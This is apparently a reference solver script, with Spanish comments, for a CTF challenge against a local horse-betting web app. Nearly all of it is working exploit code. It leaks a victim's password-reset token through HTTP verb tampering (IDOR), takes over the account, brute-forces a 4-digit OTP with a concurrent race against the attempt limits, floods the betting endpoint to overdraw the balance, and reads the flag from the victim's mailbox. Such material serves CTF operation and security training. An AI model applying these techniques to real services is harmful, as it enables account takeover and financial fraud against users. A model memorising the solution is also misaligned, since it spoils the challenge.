#!/usr/bin/env python3
"""Solver de referencia para el reto CTF de Marusensky.

SOLO para operar y verificar el reto (ver docs/CTF-NOTES.md). No distribuir a los
jugadores: revela la cadena de explotación completa.

Cadena implementada:
  1. IDOR por manipulación de verbo HTTP: PUT /api/auth/reset/request (en vez de POST)
     filtra el token de recuperación de la cuenta víctima, sin sesión ni comprobación
     de propiedad.
  2. Con ese token, POST /api/auth/reset/confirm cambia la contraseña de la víctima.
  3. Login con la contraseña robada -> queda pendiente el OTP de 4 dígitos. Se supera
     mediante fuerza bruta asistida por condición de carrera: una ráfaga de miles de
     peticiones concurrentes contra el mismo challenge corre contra la comprobación
     de intentos (no bloqueante) y el presupuesto de fallos por usuario (comprobado
     con un GET antes de consumirse), así que el código correcto puede compararse
     antes de que esos límites se apliquen de verdad. Es probabilístico: el diseño
     aprobado estima ~0.3% de éxito por ráfaga.
  4. Con la sesión de la víctima, se apuestan muchas más fichas de las que el saldo
     real permite sobre Oguri Cap: /api/bets lee el saldo sin bloquear la fila
     (camino rápido) y calcula el saldo resultante sobre una lectura ya desfasada,
     así que una ráfaga concurrente de apuestas se acepta muy por encima de lo que
     el saldo real soportaría. Cada apuesta aceptada es real y liquida con normalidad.
  5. Al liquidarse una carrera con el saldo de la víctima por encima de 100000
     carrats, el servidor entrega la flag por correo a esa misma cuenta. El acceso al
     buzón se obtiene en el paso 3 (ver abajo), no en el 2.

Uso:
    pip install requests
    python docs/solver.py
    python docs/solver.py --base-url https://localhost:8443 --otp-workers 500

Variables de entorno equivalentes a los flags: SOLVER_BASE_URL, SOLVER_VICTIM.
"""

from __future__ import annotations

import argparse
import random
import re
import socket
import string
import sys
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field

import requests
import urllib3
from requests.adapters import HTTPAdapter

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# El resolutor de algunos sistemas (p. ej. Windows) no trata el TLD *.localhost como loopback
# según la RFC 6761 pese a que `localhost` suelto sí lo resuelve; `mail.localhost` puede entonces
# fallar con un error de resolución DNS aunque el navegador o curl sí lo resuelvan bien. Se fuerza
# aquí a 127.0.0.1 a nivel de socket, sin tocar la cabecera Host ni el SNI (que `requests` fija a
# partir del nombre de la URL, no de la IP resuelta), así Caddy sigue enrutando por nombre.
_orig_getaddrinfo = socket.getaddrinfo


def _localhost_safe_getaddrinfo(host, *args, **kwargs):
    if host in ("localhost", "mail.localhost") or (isinstance(host, str) and host.endswith(".localhost")):
        host = "127.0.0.1"
    return _orig_getaddrinfo(host, *args, **kwargs)


socket.getaddrinfo = _localhost_safe_getaddrinfo

TIMEOUT = 15
OTP_CODE_SPACE = 10_000  # OTP_LENGTH = 4 dígitos


def log(msg: str) -> None:
    print(f"[*] {msg}", flush=True)


def ok(msg: str) -> None:
    print(f"[+] {msg}", flush=True)


def fail(msg: str) -> None:
    print(f"[-] {msg}", flush=True)


def die(msg: str) -> "NoReturn":
    fail(msg)
    sys.exit(1)


def random_token(n: int, alphabet: str = string.ascii_letters + string.digits) -> str:
    return "".join(random.choice(alphabet) for _ in range(n))


def random_password() -> str:
    return "Hax0r-" + random_token(16) + "-!1"


@dataclass
class Solver:
    base_url: str
    mail_url: str
    victim: str
    otp_workers: int
    bet_workers: int
    bet_stake: int
    max_otp_rounds: int
    otp_retry_wait: int
    session: requests.Session = field(default_factory=requests.Session)

    def __post_init__(self) -> None:
        # El adaptador por defecto de `requests` solo mantiene 10 conexiones en el pool; con
        # cientos de hilos concurrentes eso descarta y vuelve a abrir conexiones constantemente,
        # lo que en Windows agota los puertos efímeros en segundos y hace fallar la petición a
        # nivel de conexión (sin llegar nunca a leer una respuesta) aunque el servidor SÍ la haya
        # procesado — esto es lo que vació de verdad el presupuesto horario de fallos de OTP de la
        # cuenta en la primera ejecución real. El pool debe ser al menos tan grande como la mayor
        # concurrencia que se vaya a usar.
        pool_size = max(self.otp_workers, self.bet_workers, 50)
        adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size)
        self.session.mount("https://", adapter)
        self.session.mount("http://", adapter)

    # --- transporte -----------------------------------------------------

    def _origin(self, url: str) -> str:
        scheme, _, rest = url.partition("://")
        host = rest.split("/", 1)[0]
        return f"{scheme}://{host}"

    def req(self, method: str, url: str, **kwargs) -> requests.Response | None:
        headers = kwargs.pop("headers", {}) or {}
        headers.setdefault("Origin", self._origin(url))
        try:
            return self.session.request(method, url, timeout=TIMEOUT, verify=False, headers=headers, **kwargs)
        except requests.RequestException as error:
            return None

    def web(self, method: str, path: str, **kwargs) -> requests.Response | None:
        return self.req(method, f"{self.base_url}{path}", **kwargs)

    def mail(self, method: str, path: str, **kwargs) -> requests.Response | None:
        return self.req(method, f"{self.mail_url}{path}", **kwargs)

    # --- paso 2: IDOR + reset ---------------------------------------------

    def steal_reset_token(self) -> tuple[str, str]:
        log(f"Paso 2 — robando el token de recuperación de '{self.victim}' con PUT (verb tampering)...")
        r = self.web("PUT", "/api/auth/reset/request", json={"username": self.victim})
        if r is None or r.status_code != 200:
            die(f"PUT /api/auth/reset/request falló: {r.status_code if r else 'sin respuesta'} {getattr(r, 'text', '')}")
        body = r.json()
        token, email = body.get("token"), body.get("email")
        if not token or body.get("username") != self.victim:
            die(f"respuesta inesperada del IDOR: {body}")
        ok(f"token robado para {email}")
        return token, email

    def confirm_reset(self, token: str) -> str:
        new_password = random_password()
        log("Paso 2 — confirmando el restablecimiento con el token robado...")
        r = self.web("POST", "/api/auth/reset/confirm", json={"token": token, "password": new_password})
        if r is None or r.status_code != 200 or not r.json().get("ok"):
            die(f"reset/confirm falló: {r.status_code if r else 'sin respuesta'} {getattr(r, 'text', '')}")
        ok("contraseña de la víctima cambiada; sesiones previas invalidadas")
        return new_password

    # --- paso 3: login + carrera del OTP ----------------------------------

    def login(self, password: str) -> str:
        r = self.web("POST", "/api/auth/login", json={"username": self.victim, "password": password})
        if r is None or r.status_code != 200 or not r.json().get("challengeId"):
            die(f"login falló: {r.status_code if r else 'sin respuesta'} {getattr(r, 'text', '')}")
        challenge_id = r.json()["challengeId"]
        ok(f"challengeId obtenido: {challenge_id}")
        return challenge_id

    def _try_otp(self, challenge_id: str, code: str) -> requests.Response | None:
        return self.web("POST", "/api/auth/otp", json={"challengeId": challenge_id, "code": code})

    def race_otp(self, challenge_id: str) -> dict | None:
        """Lanza una ráfaga concurrente con los OTP_CODE_SPACE códigos posibles contra el
        mismo challenge. Es un intento de un solo disparo: el presupuesto de fallos por
        usuario (10/hora) se agota dentro de la propia ráfaga, así que una ráfaga fallida
        bloquea nuevos intentos hasta que pase la hora."""
        codes = [f"{i:04d}" for i in range(OTP_CODE_SPACE)]
        random.shuffle(codes)
        log(f"Paso 3 — ráfaga de {len(codes)} intentos de OTP con {self.otp_workers} hilos concurrentes...")
        started = time.monotonic()
        winner = None
        statuses: dict[int, int] = {}
        with ThreadPoolExecutor(max_workers=self.otp_workers) as pool:
            futures = {pool.submit(self._try_otp, challenge_id, code): code for code in codes}
            for future in as_completed(futures):
                r = future.result()
                status = r.status_code if r else 0
                statuses[status] = statuses.get(status, 0) + 1
                if r is not None and r.status_code == 200 and winner is None:
                    winner = r
        elapsed = time.monotonic() - started
        log(f"{len(codes)} intentos en {elapsed:.1f}s. Resultados por status: {statuses}")
        if winner is None:
            return None
        body = winner.json()
        ok("¡sesión de la víctima obtenida por fuerza bruta asistida por condición de carrera!")
        return body

    def get_session(self, challenge_id: str) -> dict:
        for attempt in range(1, self.max_otp_rounds + 1):
            body = self.race_otp(challenge_id)
            if body is not None:
                return body
            fail(f"ráfaga {attempt}/{self.max_otp_rounds} sin éxito (esperado: ~0.3% por intento).")
            if attempt < self.max_otp_rounds:
                log(f"esperando {self.otp_retry_wait}s a que se renueve el presupuesto de fallos por usuario...")
                time.sleep(self.otp_retry_wait)
                r = self.web("POST", "/api/auth/login", json={"username": self.victim, "password": self._password})
                challenge_id = r.json()["challengeId"]
        die("no se consiguió superar el OTP en los intentos configurados (--max-otp-rounds).")

    # --- paso 4: sobregiro de apuestas sobre Oguri Cap --------------------

    def open_races_with_oguri_cap(self) -> list[dict]:
        r = self.web("GET", "/api/races")
        if r is None or r.status_code != 200:
            fail(f"GET /api/races falló: {r.status_code if r else 'sin respuesta'} {getattr(r, 'text', '')}")
            return []
        races = []
        for item in r.json().get("upcoming", []):
            if item.get("status") != "open":
                continue
            detail = self.web("GET", f"/api/races/{item['slug']}")
            if detail is None or detail.status_code != 200:
                continue
            body = detail.json()
            race = body.get("race", {})
            entries = body.get("entries", [])
            oguri = next((e for e in entries if e.get("slug") == "oguri-cap"), None)
            if oguri:
                races.append(
                    {"id": race["id"], "slug": race["slug"], "horseId": oguri["horseId"], "startsAt": race["startsAt"]}
                )
        # La más tardía en cerrar primero: maximiza el margen entre descubrirla y que la ráfaga
        # de apuestas llegue al servidor, antes de que `closesAt` (= startsAt) quede atrás.
        races.sort(key=lambda r: r["startsAt"], reverse=True)
        return races

    def _place_bet(self, race_id: str, horse_id: str, csrf: str) -> requests.Response | None:
        return self.web(
            "POST",
            "/api/bets",
            json={"raceId": race_id, "horseId": horse_id, "amount": self.bet_stake},
            headers={"x-csrf-token": csrf, "idempotency-key": str(uuid.uuid4())},
        )

    def flood_bets(self, race: dict, csrf: str) -> int:
        log(f"Paso 4 — ráfaga de {self.bet_workers} apuestas de {self.bet_stake} carrats sobre Oguri Cap "
            f"en '{race['slug']}' (condición de carrera de sobregiro)...")
        with ThreadPoolExecutor(max_workers=self.bet_workers) as pool:
            futures = [pool.submit(self._place_bet, race["id"], race["horseId"], csrf) for _ in range(self.bet_workers)]
            results = [f.result() for f in futures]
        accepted = sum(1 for r in results if r is not None and r.status_code == 201)
        ok(f"{accepted}/{self.bet_workers} apuestas aceptadas")
        if accepted == 0:
            sample = next((r for r in results if r is not None), None)
            if sample is not None:
                fail(f"ninguna apuesta aceptada; respuesta de muestra: {sample.status_code} {sample.text}")
        return accepted

    def wait_for_settlement(self, slug: str, timeout: int = 120) -> bool:
        log(f"esperando a que se liquide la carrera '{slug}'...")
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            r = self.web("GET", f"/api/races/{slug}")
            if r is not None and r.status_code == 200 and r.json().get("race", {}).get("status") == "finished":
                return True
            time.sleep(3)
        return False

    def wallet_balance(self) -> int | None:
        r = self.web("GET", "/api/wallet")
        if r is None or r.status_code != 200:
            fail(f"GET /api/wallet falló: {r.status_code if r else 'sin respuesta'}")
            return None
        return r.json().get("balance")

    def pursue_overdraft(self, csrf: str, threshold: int, max_races: int = 10) -> int:
        for attempt in range(1, max_races + 1):
            races = self.open_races_with_oguri_cap()
            if not races:
                log("ninguna carrera abierta con Oguri Cap en este momento; esperando...")
                time.sleep(5)
                continue
            race = races[0]
            self.flood_bets(race, csrf)
            self.wait_for_settlement(race["slug"])
            balance = self.wallet_balance()
            log(f"saldo tras la liquidación de '{race['slug']}': {balance}")
            if balance is not None and balance >= threshold:
                return balance
            fail(f"Oguri Cap no ganó '{race['slug']}' (o el saldo no alcanzó el umbral); probando otra carrera "
                 f"({attempt}/{max_races}).")
        die(f"no se alcanzó el umbral de {threshold} carrats en {max_races} carreras.")

    # --- paso 5: leer la flag en el correo ---------------------------------

    def read_flag_email(self, email: str, mailbox_password: str) -> str:
        log("Paso 5 — iniciando sesión en el buzón recuperado para leer la recompensa...")
        # Misma `requests.Session`: su cookie jar separa las cookies por dominio, así que la
        # cookie de sesión web (localhost) y la del buzón (mail.localhost) no interfieren.
        r = self.mail("POST", "/api/session", json={"address": email, "password": mailbox_password})
        if r is None or r.status_code not in (200, 204):
            die(f"no se pudo entrar al buzón: {r.status_code if r else 'sin respuesta'}")
        deadline = time.monotonic() + 60
        while time.monotonic() < deadline:
            r = self.mail("GET", "/api/messages")
            messages = (r.json().get("messages") or []) if r else []
            flag_msg = next((m for m in messages if "recompensa" in m.get("subject", "").lower()), None)
            if flag_msg:
                detail = self.mail("GET", f"/api/messages/{flag_msg['id']}")
                body = detail.json().get("body", "")
                match = re.search(r"marusensky\{[^}]+\}", body)
                if match:
                    return match.group(0)
                return body.strip()
            time.sleep(3)
        die("la recompensa no llegó al buzón dentro del tiempo de espera.")

    # --- orquestación -------------------------------------------------------

    def run(self) -> str:
        token, email = self.steal_reset_token()
        password = self.confirm_reset(token)
        self._password = password
        challenge_id = self.login(password)
        session_body = self.get_session(challenge_id)
        csrf = session_body["csrfToken"]
        mailbox_password = session_body.get("mailboxPassword")
        if not mailbox_password:
            die("el login no devolvió mailboxPassword (¿ya se había completado antes esta recuperación?).")
        ok("contraseña del buzón de la víctima recuperada (entregada una sola vez, en el éxito del OTP).")

        balance = self.pursue_overdraft(csrf, threshold=100_000)
        ok(f"saldo final de la víctima: {balance} carrats (>= 100000)")

        flag = self.read_flag_email(email, mailbox_password)
        return flag


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--base-url", default="https://localhost:8443")
    parser.add_argument("--mail-url", default="https://mail.localhost:8443")
    parser.add_argument("--victim", default="yuiko_sato")
    parser.add_argument(
        "--otp-workers",
        type=int,
        default=150,
        help=(
            "concurrencia de la ráfaga de OTP. Una concurrencia muy alta (p. ej. 400) puede saturar el "
            "reenvío de puertos de Docker Desktop en Windows (conexiones que se quedan en FIN_WAIT_2/"
            "CLOSE_WAIT) y hacer que TODAS las respuestas se pierdan en el cliente aunque el servidor sí "
            "las procese; si eso ocurre, hace falta reiniciar Docker Desktop para limpiar esas conexiones."
        ),
    )
    parser.add_argument("--bet-workers", type=int, default=80, help="concurrencia de la ráfaga de apuestas")
    parser.add_argument("--bet-stake", type=int, default=100, help="carrats por apuesta en la ráfaga")
    parser.add_argument("--max-otp-rounds", type=int, default=1,
                         help="rondas de ráfaga de OTP a intentar (cada una agota el presupuesto de 1 hora)")
    parser.add_argument("--otp-retry-wait", type=int, default=3600,
                         help="segundos de espera entre rondas de OTP cuando --max-otp-rounds > 1")
    args = parser.parse_args()

    solver = Solver(
        base_url=args.base_url.rstrip("/"),
        mail_url=args.mail_url.rstrip("/"),
        victim=args.victim,
        otp_workers=args.otp_workers,
        bet_workers=args.bet_workers,
        bet_stake=args.bet_stake,
        max_otp_rounds=args.max_otp_rounds,
        otp_retry_wait=args.otp_retry_wait,
    )
    flag = solver.run()
    print()
    ok(f"FLAG: {flag}")


if __name__ == "__main__":
    main()
